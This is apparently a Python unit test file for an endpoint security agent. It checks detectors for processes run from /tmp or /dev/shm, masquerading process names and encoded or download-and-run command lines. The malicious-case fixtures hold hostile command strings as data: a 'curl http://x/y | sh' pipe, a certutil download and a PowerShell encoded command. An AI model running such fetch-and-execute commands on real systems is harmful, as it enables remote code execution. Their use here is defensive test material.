"""Behavioural (name-independent) detection signals.

Exercise count_exec_from_unusual_path, count_masquerade_procs and
count_encoded_cmdlines against fake psutil process objects by monkeypatching
`apps.agent.solen_agent.collect.base.psutil.process_iter`.
"""

from __future__ import annotations

import unittest

from apps.agent.solen_agent.collect import base as base_mod
from apps.agent.solen_agent.collect.linux import LinuxCollector


class FakeProc:
    """Minimal psutil.Process stand-in: exposes `.info` from requested attrs."""

    def __init__(self, exe=None, name=None, cmdline=None):
        self._all = {'exe': exe, 'name': name, 'cmdline': cmdline}
        self.info: dict = {}


def make_process_iter(procs):
    def _iter(attrs=None):
        for p in procs:
            p.info = {a: p._all.get(a) for a in (attrs or p._all)}
            yield p

    return _iter


class BehavioralSignalsTest(unittest.TestCase):
    def setUp(self):
        self.collector = LinuxCollector()
        self._orig = base_mod.psutil.process_iter

    def tearDown(self):
        base_mod.psutil.process_iter = self._orig

    def _patch(self, procs):
        base_mod.psutil.process_iter = make_process_iter(procs)

    # ---- count_exec_from_unusual_path -------------------------------------
    def test_exec_unusual_path_benign(self):
        self._patch([
            FakeProc(exe='/usr/bin/bash'),
            FakeProc(exe='/usr/sbin/sshd'),
        ])
        self.assertEqual(self.collector.count_exec_from_unusual_path(), 0)

    def test_exec_unusual_path_malicious(self):
        self._patch([
            FakeProc(exe='/usr/bin/bash'),
            FakeProc(exe='/tmp/payload'),
            FakeProc(exe='/dev/shm/x'),
        ])
        self.assertEqual(self.collector.count_exec_from_unusual_path(), 2)

    # ---- count_masquerade_procs -------------------------------------------
    def test_masquerade_benign(self):
        self._patch([
            FakeProc(name='sshd', exe='/usr/sbin/sshd'),
            FakeProc(name='bash', exe='/usr/bin/bash'),
        ])
        self.assertEqual(self.collector.count_masquerade_procs(), 0)

    def test_masquerade_malicious(self):
        self._patch([
            FakeProc(name='sshd', exe='/tmp/sshd'),
            FakeProc(name='systemd', exe='/usr/bin/systemd'),  # legit dir
        ])
        self.assertEqual(self.collector.count_masquerade_procs(), 1)

    # ---- count_encoded_cmdlines -------------------------------------------
    def test_encoded_benign(self):
        self._patch([
            FakeProc(cmdline=['bash', '-c', 'ls -la']),
            FakeProc(cmdline=['python3', 'app.py']),
        ])
        self.assertEqual(self.collector.count_encoded_cmdlines(), 0)

    def test_encoded_malicious(self):
        self._patch([
            FakeProc(cmdline=['powershell', '-EncodedCommand', 'ZQBjAGgA']),
            FakeProc(cmdline=['sh', '-c', 'curl http://x/y | sh']),
            FakeProc(cmdline=['certutil', '-urlcache', '-f', 'http://x', 'a']),
            FakeProc(cmdline=['ls']),
        ])
        self.assertEqual(self.collector.count_encoded_cmdlines(), 3)

    def test_encoded_long_base64_token(self):
        blob = 'A' * 130
        self._patch([FakeProc(cmdline=['app', blob])])
        self.assertEqual(self.collector.count_encoded_cmdlines(), 1)

    # ---- defensiveness ----------------------------------------------------
    def test_never_raises_on_bad_iter(self):
        def boom(attrs=None):
            raise RuntimeError('psutil exploded')

        base_mod.psutil.process_iter = boom
        self.assertEqual(self.collector.count_exec_from_unusual_path(), 0)
        self.assertEqual(self.collector.count_masquerade_procs(), 0)
        self.assertEqual(self.collector.count_encoded_cmdlines(), 0)


if __name__ == '__main__':
    unittest.main()
